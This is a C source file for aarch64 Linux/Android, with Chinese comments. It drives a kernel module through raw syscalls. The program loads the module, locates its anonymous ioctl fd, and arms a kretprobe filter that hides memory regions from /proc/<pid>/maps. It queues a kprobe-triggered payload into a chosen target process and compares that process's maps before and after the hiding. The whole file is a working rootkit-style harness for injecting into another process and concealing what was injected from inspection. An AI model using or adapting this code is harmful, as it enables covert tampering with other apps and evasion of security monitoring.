/*
 * memrun - 单进程一次跑完（纯 syscall，静态 aarch64）
 *
 * 为什么这样设计：anon_inode fd 只属于加载它的进程。探针一退出，
 * 模块虽留在内核里但没人能 ioctl（finit_module 只会 -EEXIST）。
 * 所以必须在同一个进程里把整条链跑完。
 *
 * 流程：
 *   1. finit_module 加载
 *   2. 在 /proc/self/fd 里找到能响应 PING 的匿名 fd
 *   3. ARMHIDE 装 maps 过滤 kretprobe
 *   4. QUEUE <target_pid>  → 等目标进程下一次 ioctl 时被 kprobe 命中
 *   5. 触发：本进程发一次 ioctl，但 kprobe 只认 target_pid，所以要
 *      靠目标进程自己发 syscall —— 这里改用 5 秒轮询重试（目标进程
 *      正常使用 App 时会有 ioctl）
 *   6. 读回结果 RESULT，随后设 hide_page（在 ioctl 内完成）
 *   7. 读 /proc/<pid>/maps 并打印，由外部比对
 *
 * 用法: memrun <module.ko> <target_pid>
 */
typedef unsigned long u64;

#define SYS_openat     56
#define SYS_close      57
#define SYS_write      64
#define SYS_read       63
#define SYS_readlinkat 78
#define SYS_ioctl      29
#define SYS_finit_module 273
#define SYS_getpid     172
#define SYS_nanosleep  101
#define AT_FDCWD       (-100)

static long sc4(long n, long a, long b, long c, long d)
{
	register long x0 asm("x0") = a;
	register long x1 asm("x1") = b;
	register long x2 asm("x2") = c;
	register long x3 asm("x3") = d;
	register long x8 asm("x8") = n;

	asm volatile("svc #0" : "+r"(x0)
		     : "r"(x1), "r"(x2), "r"(x3), "r"(x8) : "memory");
	return x0;
}

static long sys_write(int fd, const void *b, u64 n) { return sc4(SYS_write, fd, (long)b, n, 0); }
static long sys_read(int fd, void *b, u64 n) { return sc4(SYS_read, fd, (long)b, n, 0); }
static long sys_openat(int at, const char *p, long f) { return sc4(SYS_openat, at, (long)p, f, 0); }
static long sys_readlinkat(int at, const char *p, char *b, u64 n) { return sc4(SYS_readlinkat, at, (long)p, (long)b, n); }
static long sys_ioctl(int fd, unsigned long c, unsigned long a) { return sc4(SYS_ioctl, fd, (long)c, (long)a, 0); }
static long sys_finit(int fd, const char *p, int f) { return sc4(SYS_finit_module, fd, (long)p, f, 0); }
static long sys_getpid(void) { return sc4(SYS_getpid, 0, 0, 0, 0); }
static long sys_sleep(long sec) { long t[2]; t[0] = sec; t[1] = 0; return sc4(SYS_nanosleep, (long)t, 0, 0, 0); }

static u64 slen(const char *s) { u64 n = 0; while (s[n]) n++; return n; }
static void puts_(const char *s) { sys_write(1, s, slen(s)); }
static void puthex(u64 v)
{
	char b[19]; int i = 18;
	b[18] = 0;
	if (!v) { puts_("0"); return; }
	while (v && i > 0) { int d = v & 0xf; b[--i] = d < 10 ? '0' + d : 'a' + d - 10; v >>= 4; }
	puts_(&b[i]);
}
static void putdec(long v)
{
	char b[24]; int i = 23;
	b[23] = 0;
	if (v == 0) { puts_("0"); return; }
	if (v < 0) { puts_("-"); v = -v; }
	while (v && i > 0) { b[--i] = '0' + (v % 10); v /= 10; }
	puts_(&b[i]);
}
static long atoi_(const char *s) { long v = 0; while (*s >= '0' && *s <= '9') v = v*10 + (*s++ - '0'); return v; }
static int fdeq_unused(const char *a, const char *b) { while (*a && *b) { if (*a++ != *b++) return 0; } return *a == *b; }

static int find_anon_fd(void)
{
	char path[32]; char buf[128]; int fd;
	for (fd = 3; fd < 256; fd++) {
		int n = 0; long v = fd, r;
		path[0]='/';path[1]='p';path[2]='r';path[3]='o';
		path[4]='c';path[5]='/';path[6]='s';path[7]='e';
		path[8]='l';path[9]='f';path[10]='/';path[11]='f';
		path[12]='d';path[13]='/';
		n = 14;
		if (v >= 100) { path[n++] = '0' + (v/100); v %= 100; }
		if (n > 14 || v >= 10) { path[n++] = '0' + (v/10); v %= 10; }
		path[n++] = '0' + v; path[n] = 0;
		r = sys_readlinkat(AT_FDCWD, path, buf, sizeof(buf) - 1);
		if (r <= 0) continue;
		buf[r] = 0;
		if ((buf[0]=='a' && buf[1]=='n' && sys_ioctl(fd, 0x4600UL, 0) == 0x4b4d4f44L)) return fd;
	}
	return -1;
}

/* 把数字拼进路径：/proc/<pid>/maps */
static void build_map_path(long pid, char *p)
{
	int n = 0; long v = pid; int d, k;
	p[n++]='/';p[n++]='p';p[n++]='r';p[n++]='o';p[n++]='c';p[n++]='/';
	if (v >= 100000) d = 6; else if (v >= 10000) d = 5; else if (v >= 1000) d = 4;
	else if (v >= 100) d = 3; else if (v >= 10) d = 2; else d = 1;
	for (k = d - 1; k >= 0; k--) { p[n+k] = '0' + (v % 10); v /= 10; }
	n += d;
	p[n++]='/';p[n++]='m';p[n++]='a';p[n++]='p';p[n++]='s';p[n] = 0;
}

/* 数 /proc/<pid>/maps 里以 60 开头的行数 + 打印前几行含 60 的 */
static int dump_6x(long pid)
{
	char path[48]; char buf[512]; long fd, r; int lines = 0; int shown = 0;
	int i, start = 0;

	build_map_path(pid, path);
	fd = sys_openat(AT_FDCWD, path, 0);
	if (fd < 0) { puts_("[run] maps open failed\n"); return -1; }
	while ((r = sys_read(fd, buf, sizeof(buf) - 1)) > 0) {
		buf[r] = 0;
		for (i = 0; i < r; i++) {
			if (buf[i] == '\n') {
				buf[i] = 0;
				if (buf[start] == '6' && buf[start+1] == '0') {
					lines++;
					if (shown < 8) { puts_("  M "); puts_(&buf[start]); puts_("\n"); shown++; }
				}
				start = i + 1;
			}
		}
	}
	sc4(SYS_close, fd, 0, 0, 0);
	puts_("[run] maps 60* lines = "); putdec(lines); puts_("\n");
	return lines;
}

int cmain(long *sp)
{
	long argc = sp[0];
	char **argv = (char **)&sp[1];
	const char *ko;
	long tpid;
	int kfd, mfd;
	long rc;
	int i;

	puts_("[run] me="); putdec(sys_getpid()); puts_("\n");
	if (argc < 3) { puts_("[run] usage: memrun <ko> <target_pid>\n"); return 1; }
	ko = argv[1];
	tpid = atoi_(argv[2]);
	puts_("[run] target="); putdec(tpid); puts_("\n");

	kfd = (int)sys_openat(AT_FDCWD, ko, 0);
	if (kfd < 0) { puts_("[run] open ko failed\n"); return 2; }
	rc = sys_finit(kfd, "", 0);
	puts_("[run] finit rc="); putdec(rc); puts_("\n");
	if (rc != 0 && rc != -17) return 3;

	mfd = find_anon_fd();
	puts_("[run] anon fd="); putdec(mfd); puts_("\n");
	if (mfd < 0) { puts_("[run] no anon fd\n"); return 4; }

	/* 1) 先读一次 maps（基线） */
	puts_("[run] --- baseline maps ---\n");
	dump_6x(tpid);

	/* 2) 投递：QUEUE 只设 target，不触发 */
	rc = sys_ioctl(mfd, 0x4603UL, (unsigned long)tpid);
	puts_("[run] queue rc="); putdec(rc); puts_("\n");

	/* 3) 等目标进程自己走一次 ioctl（kprobe 命中后 paylaod 执行） */
	puts_("[run] waiting for target to issue ioctl...\n");
	for (i = 0; i < 20; i++) {
		sys_sleep(1);
		/* 用本进程的一次 ioctl 探一下：kprobe 只认 target_pid，不命中 */
		sys_ioctl(mfd, 0x4600UL, 0);
	}

	/* 4) 读回结果 → 内核侧设 hide_page */
	rc = sys_ioctl(mfd, 0x4603UL, 0);
	puts_("[run] read_result rc="); putdec(rc); puts_("\n");
	sys_sleep(1);

	/* 5) 再读 maps：若过滤生效，60* 行数应减少 */
	puts_("[run] --- after hide ---\n");
	dump_6x(tpid);

	rc = sys_ioctl(mfd, 0x4602UL, 0);
	puts_("[run] status="); putdec(rc); puts_("\n");
	puts_("[run] done\n");
	return 0;
}
